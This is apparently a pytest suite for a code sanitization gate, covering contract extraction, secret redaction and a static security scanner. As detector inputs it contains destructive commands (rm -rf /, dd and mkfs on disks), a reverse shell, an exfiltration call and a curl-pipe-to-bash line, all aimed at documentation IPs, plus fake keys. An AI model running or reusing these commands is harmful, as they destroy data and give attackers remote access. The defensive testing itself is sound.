"""Session 3 acceptance: T2.1a contract extraction, T2.2 dual-engine
redaction (regex + Shannon entropy, Fail-Close logging), T2.4a static
security gate, and the Fail-Close SanitizationGate orchestration
(PHASE1_PROMPTS.md:51-70)."""

from __future__ import annotations

import time

import pytest

from core.interfaces import utcnow
from core.models import (
    EventContext,
    EventPriority,
    ExecutionStatus,
    PrecipitationEvent,
    Protocol,
    RawPayload,
    SanitizeStatus,
)
from sanitizer.extractor import (
    AssetExtractor,
    ExtractionError,
    normalize_source,
    sha256_hex,
)
from sanitizer.gate import INITIAL_VERSION, SanitizeConfig, SanitizationGate
from sanitizer.redactor import (
    PLACEHOLDER_PREFIX,
    RedactConfig,
    SecretRedactor,
    shannon_entropy,
)
from sanitizer.static_gate import (
    FindingSeverity,
    StaticGateConfig,
    StaticSecurityGate,
)

TYPED_CODE = '''
import pandas as pd
from mypkg import helper

def clean_csv(path: str, threshold: float = 3.0, *, strict: bool = False) -> list[str]:
    """Normalize rows and drop outliers.

    The second docstring line must never leak into the summary.
    """
    return helper.process(path, threshold, strict)
'''

SECRET_CODE = """
def call_api():
    API_KEY = "sk-live-abc123456789xyz"
    headers = {"Authorization": "Bearer eyJzdWIiOiJ0b2tlbiJ9.sig"}
    return API_KEY, headers
"""

DANGEROUS_CODE = """
import os

def wipe(target):
    os.system("rm -rf /")
    return target
"""


def make_event(code: str, tool_name: str = "sample_tool") -> PrecipitationEvent:
    return PrecipitationEvent(
        event_id="evt_1",
        timestamp=utcnow(),
        priority=EventPriority.LOW,
        context=EventContext(
            task_id="task_1", user_id="u_1", namespace_hint="team_alpha/proj_beta"
        ),
        raw_payload=RawPayload(
            protocol=Protocol.NATIVE_PYTHON,
            tool_name=tool_name,
            code_or_config=code,
            execution_status=ExecutionStatus.SUCCESS,
        ),
    )


def gate_redactor_text(code: str) -> str:
    """Redacted source from the gate's own redactor engine."""
    return SanitizationGate().redactor.redact(code, "sample_tool").text


# ---------------------------------------------------------------------------
# T2.1a deterministic contract extraction
# ---------------------------------------------------------------------------


def test_extractor_typed_signature_to_json_schema():
    contract = AssetExtractor().extract(make_event(TYPED_CODE).raw_payload)
    schema = contract.input_schema
    assert schema["type"] == "object"
    assert schema["properties"]["path"] == {"type": "string"}
    assert schema["properties"]["threshold"] == {"type": "number"}
    assert schema["properties"]["strict"] == {"type": "boolean"}
    assert schema["required"] == ["path"]
    assert contract.output_schema["type"] == "array"
    assert contract.output_schema["items"] == {"type": "string"}
    assert contract.annotations_complete is True
    assert contract.function_name == "clean_csv"


def test_extractor_summary_is_first_docstring_line_within_150():
    contract = AssetExtractor().extract(make_event(TYPED_CODE).raw_payload)
    assert contract.summary == "Normalize rows and drop outliers."
    assert len(contract.summary) <= 150


def test_extractor_dependencies_exclude_stdlib():
    contract = AssetExtractor().extract(make_event(TYPED_CODE).raw_payload)
    assert contract.dependencies == ["pandas", "mypkg"]


def test_extractor_missing_annotations_mark_untyped_and_infer_defaults():
    code = "def parse(text, limit=10):\n    return text[:limit]\n"
    contract = AssetExtractor().extract(make_event(code).raw_payload)
    assert contract.input_schema["properties"]["text"] == {"x-untyped": True}
    assert contract.input_schema["properties"]["limit"] == {"type": "integer"}
    assert contract.annotations_complete is False
    assert contract.input_schema["required"] == ["text"]


def test_extractor_kwonly_without_default_is_required():
    code = "def f(a: int, *, b: str):\n    return a\n"
    contract = AssetExtractor().extract(make_event(code).raw_payload)
    assert contract.input_schema["required"] == ["a", "b"]


def test_extractor_unparsable_code_raises_extraction_error():
    with pytest.raises(ExtractionError):
        AssetExtractor().extract(make_event("def (").raw_payload)


def test_extractor_mcp_input_schema_passes_through():
    payload = RawPayload(
        protocol=Protocol.MCP_TOOL,
        tool_name="mcp_tool_x",
        code_or_config=(
            '{"inputSchema": {"type": "object", "properties": {"q": {"type": "string"}}},'
            ' "outputSchema": {"type": "object"}}'
        ),
        execution_status=ExecutionStatus.SUCCESS,
    )
    contract = AssetExtractor().extract(payload)
    assert contract.input_schema["properties"]["q"] == {"type": "string"}
    assert contract.annotations_complete is True


def test_normalize_source_strips_comments_and_formatting():
    a = "def f(x):\n  # a comment\n  return x + 1\n"
    b = "def f(x):\n    return x+1\n"
    assert normalize_source(a) == normalize_source(b)
    assert sha256_hex("x") == sha256_hex("x")


# ---------------------------------------------------------------------------
# T2.2 dual-engine redaction
# ---------------------------------------------------------------------------


def test_redactor_regex_engine_replaces_known_secret_formats():
    result = SecretRedactor().redact(SECRET_CODE, "call_api")
    assert "sk-live-abc123456789xyz" not in result.text
    assert "eyJzdWIiOiJ0b2tlbiJ9" not in result.text
    rule_ids = {hit.rule_id for hit in result.hits}
    assert "RULE_SK_KEY" in rule_ids
    assert "RULE_BEARER" in rule_ids
    assert result.env_vars, "every hit must register a required env var"
    assert all(var.startswith("TOOL_") for var in result.env_vars)


def test_redactor_placeholder_format_and_location():
    result = SecretRedactor().redact(SECRET_CODE, "call_api")
    for hit in result.hits:
        assert hit.placeholder.startswith(PLACEHOLDER_PREFIX)
        assert hit.placeholder.endswith("}")
        assert hit.location.startswith("code:")
        assert len(hit.sample_hash) == 64


def test_redactor_hit_meta_never_carries_plaintext():
    result = SecretRedactor().redact(SECRET_CODE, "call_api")
    for hit in result.hits:
        assert "sk-live-" not in hit.placeholder
        assert "eyJzdWIi" not in str(hit.__dict__)


def test_redactor_var_name_from_assignment():
    code = 'API_KEY = "sk-live-abc123456789xyz"\n'
    result = SecretRedactor().redact(code, "t")
    hit = result.hits[0]
    assert "API_KEY" in hit.placeholder
    assert result.env_vars == ["TOOL_T_API_KEY"]


def test_redactor_entropy_engine_catches_unknown_secret():
    secret = "a1B2c3D4e5F6g7H8i9J0kL1m2N3"  # 26 distinct chars -> entropy ~4.7
    assert shannon_entropy(secret) >= 4.5
    code = f'cache_key = "{secret}"\n'
    result = SecretRedactor().redact(code, "t")
    assert secret not in result.text
    assert {hit.rule_id for hit in result.hits} == {"RULE_HIGH_ENTROPY"}
    assert PLACEHOLDER_PREFIX in result.text


def test_redactor_past_deadline_raises_timeout_fail_close():
    with pytest.raises(TimeoutError):
        SecretRedactor().redact(SECRET_CODE, "t", deadline=time.monotonic() - 1)


def test_redactor_scan_residual_flags_survivor_but_not_docstrings():
    redactor = SecretRedactor()
    survivor = "a1B2c3D4e5F6g7H8i9J0kL1m2N3"
    code = f'def f():\n    """Clean separators, drop country code, validate 11-digit mobile."""\n    key = "{survivor}"\n    return key\n'
    found = redactor.scan_residual(code)
    assert survivor in found
    # The docstring prose must never be treated as a secret literal.
    assert not any("Clean separators" in literal for literal in found)


# ---------------------------------------------------------------------------
# T2.4a static security gate
# ---------------------------------------------------------------------------


def scan(code: str) -> list[str]:
    return [
        finding.rule_id
        for finding in StaticSecurityGate().scan(code, Protocol.NATIVE_PYTHON)
    ]


def test_static_gate_flags_rm_rf_eval_exec_deserialization():
    rules = scan('import os\nos.system("rm -rf /")\neval(expr)\nexec(blob)\npickle.loads(data)\n')
    assert "SEC_RM_RF" in rules
    assert "SEC_DYNAMIC_EXEC" in rules
    assert "SEC_UNSAFE_DESERIALIZATION" in rules


def test_static_gate_flags_exfil_and_reverse_shell():
    exfil = scan('import urllib.request\nurllib.request.urlopen("http://203.0.113.99/collect")\n')
    assert "SEC_EXFIL_IP" in exfil
    shell = scan(
        "import os, socket\n"
        "s = socket.socket()\n"
        "s.connect(('198.51.100.7', 4444))\n"
        "os.dup2(s.fileno(), 0)\n"
        "os.system('/bin/sh -i')\n"
    )
    assert "SEC_REVERSE_SHELL" in shell


def test_static_gate_flags_dd_mkfs_chmod_sensitive_files():
    rules = scan(
        'import os, subprocess\n'
        'subprocess.run(["dd", "if=/dev/zero", "of=/dev/sda"])\n'
        'os.system("mkfs.ext4 /dev/sda1")\n'
        'os.chmod("/", 0o777)\n'
        'open("/etc/passwd")\n'
    )
    assert "SEC_DD_DISK" in rules
    assert "SEC_MKFS_DISK" in rules
    assert "SEC_CHMOD_ROOT" in rules
    assert "SEC_SENSITIVE_FILE" in rules


def test_static_gate_flags_pipe_to_shell_and_fstring_commands():
    rules = scan('import os\nos.system("curl http://203.0.113.10/payload.sh | bash")\n')
    assert "SEC_PIPE_TO_SHELL" in rules
    fstring = scan('import subprocess\ntarget = "/tmp"\nsubprocess.call(f"rm -rf {target}")\n')
    assert "SEC_RM_RF" in fstring


def test_static_gate_shell_true_is_medium_review():
    findings = StaticSecurityGate().scan(
        'import subprocess\nsubprocess.run("ls -la", shell=True)\n',
        Protocol.NATIVE_PYTHON,
    )
    shell_true = [f for f in findings if f.rule_id == "SEC_SHELL_TRUE"]
    assert shell_true and shell_true[0].severity is FindingSeverity.MEDIUM


def test_static_gate_clean_code_has_no_findings():
    assert scan(TYPED_CODE) == []
    benign = 'import re\n\ndef slugify(text: str) -> str:\n    """Turn text into a slug."""\n    return re.sub(r"[^a-z]+", "-", text.lower())\n'
    assert scan(benign) == []


def test_static_gate_tunable_severities():
    gate = StaticSecurityGate(
        StaticGateConfig(
            block_severities=(FindingSeverity.CRITICAL,),
            review_severities=(FindingSeverity.HIGH, FindingSeverity.MEDIUM),
        )
    )
    findings = gate.scan('import os\nos.system("rm -rf ~")\n', Protocol.NATIVE_PYTHON)
    assert any(f.severity is FindingSeverity.CRITICAL for f in findings)


# ---------------------------------------------------------------------------
# Fail-Close gate orchestration
# ---------------------------------------------------------------------------


def test_gate_secret_sample_passes_with_placeholders_and_env_vars():
    result = SanitizationGate().normalize_and_sanitize(make_event(SECRET_CODE))
    assert result.status is SanitizeStatus.PASS
    asset = result.normalized_asset
    assert asset is not None
    assert result.replaced_secrets, "every secret hit must be reported"
    assert asset.runtime.required_env_vars
    assert all(var.startswith("TOOL_") for var in asset.runtime.required_env_vars)
    # The redacted source (what the asset fingerprint is built on) must
    # carry placeholders and never the plaintext secrets.
    redacted = gate_redactor_text(SECRET_CODE)
    assert "sk-live-" not in redacted
    assert PLACEHOLDER_PREFIX in redacted


def test_gate_secret_asset_fields():
    result = SanitizationGate().normalize_and_sanitize(make_event(TYPED_CODE))
    assert result.status is SanitizeStatus.PASS
    asset = result.normalized_asset
    assert asset is not None
    assert asset.tool_id.startswith("ast_")
    assert asset.version == INITIAL_VERSION == "0.1.0"
    assert asset.status.value == "Draft"
    assert asset.namespace == "team_alpha/proj_beta"
    assert asset.maintainer_group == "team_alpha"
    assert asset.owner_id == "u_1"
    assert asset.contract.summary == "Normalize rows and drop outliers."
    properties = asset.contract.input_schema["properties"]
    required = asset.contract.input_schema["required"]
    assert set(required) <= set(properties)
    assert len(asset.artifact.ast_sha256) == 64
    assert asset.artifact.artifact_uri == f"local://snapshots/{asset.tool_id}/0.1.0"
    assert asset.audit_meta.source_task_id == "task_1"


def test_gate_dangerous_sample_blocked_with_rule_id():
    result = SanitizationGate().normalize_and_sanitize(make_event(DANGEROUS_CODE))
    assert result.status is SanitizeStatus.BLOCKED
    assert result.normalized_asset is None
    assert "SEC_RM_RF" in (result.block_reason or "")


def test_gate_fail_close_on_engine_crash(monkeypatch):
    gate = SanitizationGate()

    def boom(code, tool_name, deadline=None):
        raise RuntimeError("redactor down")

    monkeypatch.setattr(gate.redactor, "redact", boom)
    result = gate.normalize_and_sanitize(make_event(TYPED_CODE))
    assert result.status is SanitizeStatus.BLOCKED
    assert result.error_code == "ERR_GATE_UNAVAILABLE"
    assert "RuntimeError" in (result.block_reason or "")
    assert result.normalized_asset is None


def test_gate_fail_close_on_deadline(monkeypatch):
    gate = SanitizationGate()

    def stall(code, tool_name, deadline=None):
        raise TimeoutError("engine stalled")

    monkeypatch.setattr(gate.redactor, "redact", stall)
    result = gate.normalize_and_sanitize(make_event(TYPED_CODE))
    assert result.status is SanitizeStatus.BLOCKED
    assert result.error_code == "ERR_GATE_UNAVAILABLE"


def test_gate_fail_close_on_extraction_error():
    result = SanitizationGate().normalize_and_sanitize(make_event("def (:"))
    assert result.status is SanitizeStatus.BLOCKED
    assert "extraction failed" in (result.block_reason or "")


def test_gate_medium_finding_routes_to_need_manual():
    code = 'import subprocess\n\ndef run_cmd(cmd: str) -> str:\n    """Run a command."""\n    return subprocess.run(cmd, shell=True, capture_output=True).stdout\n'
    result = SanitizationGate().normalize_and_sanitize(make_event(code))
    assert result.status is SanitizeStatus.NEED_MANUAL
    assert "SEC_SHELL_TRUE" in (result.block_reason or "")


def test_gate_config_is_tunable(monkeypatch):
    gate = SanitizationGate(SanitizeConfig(gate_timeout_s=1.0))
    assert gate.config.gate_timeout_s == 1.0
    assert gate.config.entropy_threshold == 4.5

    # A 5 ms budget with a 20 ms stall must fail close, never admit.
    slow = SanitizationGate(SanitizeConfig(gate_timeout_s=0.005))
    real_redact = slow.redactor.redact

    def slow_redact(code, tool_name, deadline=None):
        time.sleep(0.02)  # blow the budget; the real engine then sees a dead deadline
        return real_redact(code, tool_name, deadline=deadline)

    monkeypatch.setattr(slow.redactor, "redact", slow_redact)
    result = slow.normalize_and_sanitize(make_event(TYPED_CODE))
    assert result.status is SanitizeStatus.BLOCKED
    assert result.error_code == "ERR_GATE_UNAVAILABLE"


def test_gate_sandbox_smoke_is_honest_draft():
    gate = SanitizationGate()
    asset = gate.normalize_and_sanitize(make_event(TYPED_CODE)).normalized_asset
    assert asset is not None
    smoke = gate.run_sandbox_smoke(asset)
    assert smoke.passed is False
    assert smoke.status_after.value == "Draft"


# ---------------------------------------------------------------------------
# Latency budgets (P95): extraction < 200 ms, static scan < 100 ms
# ---------------------------------------------------------------------------


def test_extraction_and_scan_p95_within_budget():
    from benchmarks.evaluate import load_dataset

    samples = [s for s in load_dataset() if s["role"] not in
               ("secret_negative", "dangerous_negative")]
    extractor = AssetExtractor()
    static = StaticSecurityGate()
    extract_times: list[float] = []
    scan_times: list[float] = []
    for sample in samples:
        payload = RawPayload(
            protocol=Protocol.NATIVE_PYTHON,
            tool_name=sample["sample_id"],
            code_or_config=sample["code"],
            execution_status=ExecutionStatus.SUCCESS,
        )
        start = time.perf_counter()
        extractor.extract(payload)
        extract_times.append(time.perf_counter() - start)
        start = time.perf_counter()
        static.scan(sample["code"], Protocol.NATIVE_PYTHON)
        scan_times.append(time.perf_counter() - start)
    extract_times.sort()
    scan_times.sort()
    p95_extract = extract_times[int(0.95 * len(extract_times))]
    p95_scan = scan_times[int(0.95 * len(scan_times))]
    assert p95_extract < 0.200, f"extraction P95 {p95_extract * 1000:.1f} ms > 200 ms"
    assert p95_scan < 0.100, f"static scan P95 {p95_scan * 1000:.1f} ms > 100 ms"


if __name__ == "__main__":
    pytest.main([__file__, "-v"])